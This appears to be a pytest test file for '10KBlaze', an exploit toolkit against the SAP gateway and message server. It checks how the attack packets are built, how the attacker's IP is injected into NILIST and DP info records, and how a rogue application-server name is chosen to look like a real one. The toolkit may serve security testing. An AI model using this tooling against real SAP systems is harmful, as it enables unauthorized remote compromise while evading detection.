"""Tests for 10KBlaze exploit components — offline, no network access.

Covers:
  - P1 lu_name parameter (SAP Note 975044 fix)
  - App-server name derivation for betrusted registration
  - DP info blob version selection (kernel 720/742/793)
  - NILIST IP reply (PULL model) for kernel 749+
  - Exploit packet composition for S4H (kernel 793) and W74 (kernel 742)
"""

import sys
import os
import socket
import struct

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

import pytest
from sap_gw_xpg_standalone import (
    build_p1, build_p2, build_p3, build_p4,
    build_saprfc_header_v6, build_saprfcextend,
    build_saprf_dt_struct, build_sapcpic,
    pad_right, pad_right_null,
)
from sap_ms_betrusted import (
    _derive_appserver_name,
    build_dp_info, build_nilist_ip_reply,
    _nilist_ip_body, _adm_record,
    ADM_SELFIDENT, ADM_GET_NILIST_PORT,
    DP_VERSION_V11, DP_VERSION_V13, DP_VERSION_V14,
    DP_SIZE_V11, DP_SIZE_V13,
)


# ---------------------------------------------------------------------------
# P1 lu_name parameter (SAP Note 975044 fix)
# ---------------------------------------------------------------------------

class TestP1LuName:

    def test_default_lu_is_sapserv(self):
        p1 = build_p1("10.0.0.1", "00")
        lu_field = p1[30:38]  # lu at offset 30, 8 bytes
        assert lu_field == b"sapserv\x00"

    def test_default_lu_has_null_terminator(self):
        p1 = build_p1("10.0.0.1", "00")
        lu_field = p1[30:38]
        assert b"\x00" in lu_field, "lu field must contain a NUL terminator"

    def test_custom_lu_name(self):
        p1 = build_p1("10.0.0.1", "00", lu_name="ubuntu")
        lu_field = p1[30:38]
        assert lu_field[:6] == b"ubuntu"
        assert lu_field[6] == 0  # NUL terminator

    def test_lu_name_truncated_to_7(self):
        p1 = build_p1("10.0.0.1", "00", lu_name="longername")
        lu_field = p1[30:38]
        assert lu_field == b"longern\x00"

    def test_lu_dots_replaced_with_hyphens(self):
        p1 = build_p1("10.0.0.1", "00", lu_name="192.168.2.210")
        lu_field = p1[30:38]
        assert b"." not in lu_field
        assert lu_field[:7] == b"192-168"

    def test_lu_underscores_replaced_with_hyphens(self):
        p1 = build_p1("10.0.0.1", "00", lu_name="host_name")
        lu_field = p1[30:38]
        assert b"_" not in lu_field
        assert lu_field[:7] == b"host-na"

    def test_p1_total_size_unchanged(self):
        for lu in [None, "ubuntu", "a", "1234567"]:
            p1 = build_p1("10.0.0.1", "00", lu_name=lu)
            assert len(p1) == 64

    def test_service_field_unaffected_by_lu(self):
        p1_default = build_p1("10.0.0.1", "40")
        p1_custom = build_p1("10.0.0.1", "40", lu_name="ubuntu")
        assert p1_default[10:20] == p1_custom[10:20] == b"sapgw40   "


# ---------------------------------------------------------------------------
# App-server name derivation (betrusted --our-name)
# ---------------------------------------------------------------------------

class TestDeriveAppserverName:
    """Contract pins for the hostname-first SAP-convention naming shipped
    in PR #407 (follow-up to #406).  The rogue AS name mirrors SAP's own
    convention `<host>_<SID>_<NN>` (see `twtestenv1_TWT_00` in SMMS), so
    our registration is indistinguishable from a real AS in SMMS and
    advertises a plausible DNS label for the target's GW to forward-
    resolve in NILIST matching.  The IP-dash form is kept ONLY as a
    fallback for cases where the attacker-side hostname is unusable or
    would collide with a real AS already in the MS server list.

    Whether forward-DNS on the target of the hostname round-trips to
    `attacker_ip` is a TARGET-side DNS property we can't test from
    here — this file tests the NAMING CONTRACT only.
    """

    def test_primary_form_is_host_sid_nn(self, monkeypatch):
        """Primary format mirrors SAP convention: <host>_<SID>_<NN>.
        No random hex suffix, no IP in the hostname slot."""
        monkeypatch.setattr("sap_ms_betrusted.socket.gethostname",
                            lambda: "laptop-joris")
        name = _derive_appserver_name("MSG_SERVER", 0,
                                       attacker_ip="192.168.2.210",
                                       target_sid="S4H")
        assert name == "laptop-joris_S4H_00"

    def test_primary_form_uses_our_hostname_override(self):
        """Operator can override the derived hostname (pivot scenarios:
        advertise a name their corporate DNS already maps to their IP)."""
        name = _derive_appserver_name(
            "MSG_SERVER", 1,
            attacker_ip="10.0.0.5", target_sid="ABC",
            our_hostname="pivot-box01")
        assert name == "pivot-box01_ABC_01"

    def test_primary_form_sanitises_dots_and_underscores(self, monkeypatch):
        """Hostname is a single label (FQDN split on first dot); SAP's own
        field separator `_` is replaced with `-` so the AS-instance-name
        doesn't read as three fields."""
        monkeypatch.setattr("sap_ms_betrusted.socket.gethostname",
                            lambda: "host_with.under.example.com")
        name = _derive_appserver_name("MSG_SERVER", 0,
                                       attacker_ip="10.0.0.1",
                                       target_sid="S4H")
        # First label only ('host_with'), underscore replaced, lowercase.
        assert name.startswith("host-with_S4H_")
        assert "." not in name

    def test_primary_form_truncates_long_hostname(self, monkeypatch):
        """Hostname capped so the full AS-instance-name stays inside the
        40-byte `fromname` field."""
        monkeypatch.setattr(
            "sap_ms_betrusted.socket.gethostname",
            lambda: "a" * 80)
        name = _derive_appserver_name("MSG_SERVER", 0,
                                       attacker_ip="10.0.0.1",
                                       target_sid="TST")
        host_part = name.split("_")[0]
        assert len(host_part) <= 30

    def test_fallback_when_hostname_is_localhost(self, monkeypatch):
        """Generic localhost is useless for NILIST matching — fall back
        to the IP-dash form with random suffix for uniqueness."""
        monkeypatch.setattr("sap_ms_betrusted.socket.gethostname",
                            lambda: "localhost")
        name = _derive_appserver_name("MSG_SERVER", 0,
                                       attacker_ip="192.168.2.210",
                                       target_sid="S4H")
        # Falls back to IP-dash + hex4 suffix.
        assert name.startswith("192-168-2-210_S4H_00_")
        assert len(name.split("_")[-1]) == 4  # 4-hex suffix

    def test_fallback_when_hostname_is_empty(self, monkeypatch):
        monkeypatch.setattr("sap_ms_betrusted.socket.gethostname", lambda: "")
        name = _derive_appserver_name("MSG_SERVER", 0,
                                       attacker_ip="10.0.0.1",
                                       target_sid="ABC")
        assert name.startswith("10-0-0-1_ABC_00_")

    def test_fallback_when_hostname_collides_with_existing(self, monkeypatch):
        """A real AS already registered as `<host>_<SID>_<NN>` forces the
        fallback so we don't trip MSENOTUNIQUE."""
        monkeypatch.setattr("sap_ms_betrusted.socket.gethostname",
                            lambda: "twtestenv1")
        name = _derive_appserver_name(
            "MSG_SERVER", 0,
            attacker_ip="192.168.2.192", target_sid="TWT",
            existing_names=["twtestenv1_TWT_00"])
        # Fell back to IP-dash + hex4 because primary would have collided.
        assert name.startswith("192-168-2-192_TWT_00_")
        assert len(name.split("_")[-1]) == 4

    def test_existing_names_is_case_insensitive(self, monkeypatch):
        """Collision detection ignores case: `TWTESTENV1_TWT_00` in the
        MS list still blocks `twtestenv1_TWT_00`."""
        monkeypatch.setattr("sap_ms_betrusted.socket.gethostname",
                            lambda: "twtestenv1")
        name = _derive_appserver_name(
            "MSG_SERVER", 0,
            attacker_ip="192.168.2.192", target_sid="TWT",
            existing_names=["TWTESTENV1_TWT_00"])
        assert name != "twtestenv1_TWT_00"
        assert name.startswith("192-168-2-192_TWT_00_")

    def test_fallback_when_no_sid_extractable(self, monkeypatch):
        """No SID at all → still fall back to IP form so NILIST entries
        are at least operator-identifiable by IP in SMMS."""
        monkeypatch.setattr("sap_ms_betrusted.socket.gethostname",
                            lambda: "laptop")
        name = _derive_appserver_name("MSG_SERVER", 5,
                                       attacker_ip="10.0.0.1")
        # MSG_SERVER has no SID segment; without SID the primary form
        # is meaningless for NILIST matching, so fall back to IP.
        assert "10-0-0-1_05_" in name

    def test_instance_zero_padded_in_primary(self, monkeypatch):
        monkeypatch.setattr("sap_ms_betrusted.socket.gethostname",
                            lambda: "host")
        name = _derive_appserver_name("MSG_SERVER", 3,
                                       attacker_ip="10.0.0.1",
                                       target_sid="ABC")
        assert name == "host_ABC_03"

    def test_sid_extracted_from_ms_name(self, monkeypatch):
        monkeypatch.setattr("sap_ms_betrusted.socket.gethostname",
                            lambda: "laptop")
        name = _derive_appserver_name("s4hanadev_S4H_01_ms", 0,
                                       attacker_ip="10.0.0.1")
        assert "_S4H_" in name

    def test_fallback_hostname_without_ip(self, monkeypatch):
        """Both attacker_ip AND hostname unusable → synthetic `sapmap_` form."""
        monkeypatch.setattr("sap_ms_betrusted.socket.gethostname", lambda: "")
        name = _derive_appserver_name("MSG_SERVER", 0, target_sid="X")
        assert name.startswith("sapmap_")

    def test_primary_form_no_random_suffix(self, monkeypatch):
        """Real SAP AS names carry no random hex suffix — primary form
        shouldn't either (MS reaps the registration ~10s after TCP close
        per ms_registration_lifecycle_connection_bound memory)."""
        monkeypatch.setattr("sap_ms_betrusted.socket.gethostname",
                            lambda: "host")
        for _ in range(5):
            n = _derive_appserver_name("MSG_SERVER", 0,
                                        attacker_ip="1.2.3.4",
                                        target_sid="TST")
            # 3 parts: host, SID, NN — no suffix.
            assert n.count("_") == 2
            assert n == "host_TST_00"


# ---------------------------------------------------------------------------
# DP info blob — kernel version selection
# ---------------------------------------------------------------------------

class TestDpInfoKernelVersions:

    def test_dp_version_11_for_kernel_720(self):
        blob = build_dp_info("server", 0, DP_VERSION_V11)
        assert len(blob) == DP_SIZE_V11  # 203 bytes
        assert blob[1] == 11

    def test_dp_version_13_for_kernel_742(self):
        blob = build_dp_info("server", 40, DP_VERSION_V13)
        assert len(blob) == DP_SIZE_V13  # 507 bytes
        assert blob[1] == 13

    def test_dp_version_14_for_kernel_793(self):
        blob = build_dp_info("server", 0, DP_VERSION_V14)
        assert len(blob) == DP_SIZE_V13  # same wire size as v13
        assert blob[1] == 14

    def test_attacker_ip_at_dp_addr_from(self):
        for ver in [DP_VERSION_V11, DP_VERSION_V13, DP_VERSION_V14]:
            blob = build_dp_info("server", 0, ver, attacker_ip="192.168.2.210")
            ip_bytes = socket.inet_aton("192.168.2.210")
            assert ip_bytes in blob

    def test_server_name_in_blob(self):
        blob = build_dp_info("ubuntu_S4H_00_ab12", 0, DP_VERSION_V13)
        assert b"ubuntu_S4H_00_ab12" in blob


# ---------------------------------------------------------------------------
# NILIST IP reply (PULL model, kernel 749+)
# ---------------------------------------------------------------------------

class TestNilistIpReply:

    def test_contains_4_records(self):
        pkt = build_nilist_ip_reply(
            "fake_server", b"\x00" * 8,
            toname="s4hanadev_S4H_00",
            attacker_ip="192.168.2.210",
        )
        # 4 ADM records (104 bytes each). The extended ADM header for kernel
        # 749+ has 2 extra bytes (version/flags) after the eye-catcher → 36B.
        # Total: 110 (MS hdr) + 36 (ext ADM hdr) + 4*104 = 562
        assert len(pkt) == 110 + 36 + 4 * 104

    def test_selfident_opcode_present(self):
        pkt = build_nilist_ip_reply(
            "fake_server", b"\x00" * 8,
            toname="s4hanadev_S4H_00",
            attacker_ip="10.0.0.1",
        )
        # SELFIDENT (0x13) must appear somewhere in the record area
        rec_area = pkt[146:]  # 110 + 36 = 146
        assert ADM_SELFIDENT in rec_area

    def test_nilist_port_opcodes_present(self):
        pkt = build_nilist_ip_reply(
            "fake_server", b"\x00" * 8,
            toname="s4hanadev_S4H_00",
            attacker_ip="10.0.0.1",
        )
        rec_area = pkt[146:]
        # 3 records with ADM_GET_NILIST_PORT (0x3c)
        count = sum(1 for i in range(0, len(rec_area), 104) if rec_area[i:i+1] == bytes([ADM_GET_NILIST_PORT]))
        assert count >= 3

    def test_attacker_ip_in_last_record(self):
        ip = "192.168.2.210"
        pkt = build_nilist_ip_reply(
            "fake_server", b"\x00" * 8,
            toname="s4hanadev_S4H_00",
            attacker_ip=ip,
        )
        ip_bytes = socket.inet_aton(ip)
        last_rec = pkt[144 + 3 * 104:]
        assert ip_bytes in last_rec

    def test_loopback_ips_in_middle_records(self):
        pkt = build_nilist_ip_reply(
            "fake_server", b"\x00" * 8,
            toname="s4hanadev_S4H_00",
            attacker_ip="10.0.0.1",
        )
        rec2 = pkt[144 + 104: 144 + 2 * 104]
        rec3 = pkt[144 + 2 * 104: 144 + 3 * 104]
        assert socket.inet_aton("127.0.0.1") in rec2
        assert socket.inet_aton("127.0.0.2") in rec3

    def test_toname_in_header(self):
        pkt = build_nilist_ip_reply(
            "fake_server", b"\x00" * 8,
            toname="s4hanadev_S4H_00",
            attacker_ip="10.0.0.1",
        )
        toname_field = pkt[14:54]
        assert b"s4hanadev_S4H_00" in toname_field


# ---------------------------------------------------------------------------
# NILIST IP body (99-byte kernel 745+ format)
# ---------------------------------------------------------------------------

class TestNilistIpBody:

    def test_body_is_99_bytes(self):
        body = _nilist_ip_body("192.168.2.210")
        assert len(body) == 99

    def test_ip_embedded(self):
        ip = "10.20.30.40"
        body = _nilist_ip_body(ip)
        assert socket.inet_aton(ip) in body

    def test_subnet_mask_present(self):
        body = _nilist_ip_body("1.2.3.4")
        mask = socket.inet_aton("0.0.255.255")
        assert mask in body


# ---------------------------------------------------------------------------
# P2 long_lu — hostname vs IP for target identification
# ---------------------------------------------------------------------------

class TestP2LongLu:

    def test_target_hostname_in_long_lu(self):
        p2 = build_p2("10.0.0.1", target_hostname="s4hanadev")
        assert b"s4hanadev" in p2

    def test_ip_fallback_uses_hyphens(self):
        p2 = build_p2("10.0.0.1")
        assert b"10-0-0-1" in p2
        assert b"10.0.0.1" not in p2[48:]  # long_lu should not have dots

    def test_hostname_for_s4h(self):
        p2 = build_p2("192.168.2.209", target_hostname="s4hanadev")
        assert b"s4hanadev" in p2

    def test_hostname_for_w74(self):
        p2 = build_p2("192.168.2.29", target_hostname="WINWAS740")
        assert b"WINWAS740" in p2


# ---------------------------------------------------------------------------
# Exploit packet sizes — S4H vs W74 configurations
# ---------------------------------------------------------------------------

class TestExploitPacketSizes:

    def test_p1_always_64_bytes(self):
        assert len(build_p1("192.168.2.209", "00")) == 64
        assert len(build_p1("192.168.2.29", "40")) == 64

    def test_p2_always_452_bytes(self):
        assert len(build_p2("192.168.2.209")) == 452
        assert len(build_p2("192.168.2.29", target_hostname="WINWAS740")) == 452

    def test_p3_fixed_size(self):
        p3 = build_p3("conv123", "192.168.2.209", "s4hanadev", "S4H", "00",
                       "793_REL", "T_75", "000", "id", "")
        assert len(p3) > 0

    def test_p4_fixed_size(self):
        p4 = build_p4("conv123", "192.168.2.209", "s4hanadev", "S4H", "00",
                       "793_REL", "T_75", "000")
        assert len(p4) > 0


# ---------------------------------------------------------------------------
# Server name parsing — hostname extraction by SAP dispatcher
# ---------------------------------------------------------------------------

class TestServerNameHostnameExtraction:
    """SAP extracts hostname from server name by stripping _<SID>_<NN>[_<hash>].
    These tests verify our naming convention produces resolvable hostnames."""

    @staticmethod
    def _extract_hostname(server_name):
        parts = server_name.split("_")
        # SAP looks for SID (2-4 uppercase chars) and strips from there
        for i, p in enumerate(parts):
            if 2 <= len(p) <= 4 and p.isupper() and any(c.isalpha() for c in p):
                return "_".join(parts[:i])
        return server_name

    def test_ubuntu_s4h_00_extracts_ubuntu(self):
        assert self._extract_hostname("ubuntu_S4H_00") == "ubuntu"

    def test_ubuntu_s4h_00_hash_extracts_ubuntu(self):
        assert self._extract_hostname("ubuntu_S4H_00_ab12") == "ubuntu"

    def test_ubuntu_w74_40_extracts_ubuntu(self):
        assert self._extract_hostname("ubuntu_W74_40_ff00") == "ubuntu"

    def test_ip_dots_name_extracts_ip(self):
        assert self._extract_hostname("192.168.2.210_S4H_00_eb33") == "192.168.2.210"

    def test_raw_ip_resolves_via_gethostbyname(self):
        """gethostbyname('192.168.2.210') returns the IP directly —
        no /etc/hosts entry needed. This is why dots must be preserved."""
        ip_name = self._extract_hostname("192.168.2.210_S4H_00")
        assert ip_name == "192.168.2.210"  # resolves via gethostbyname
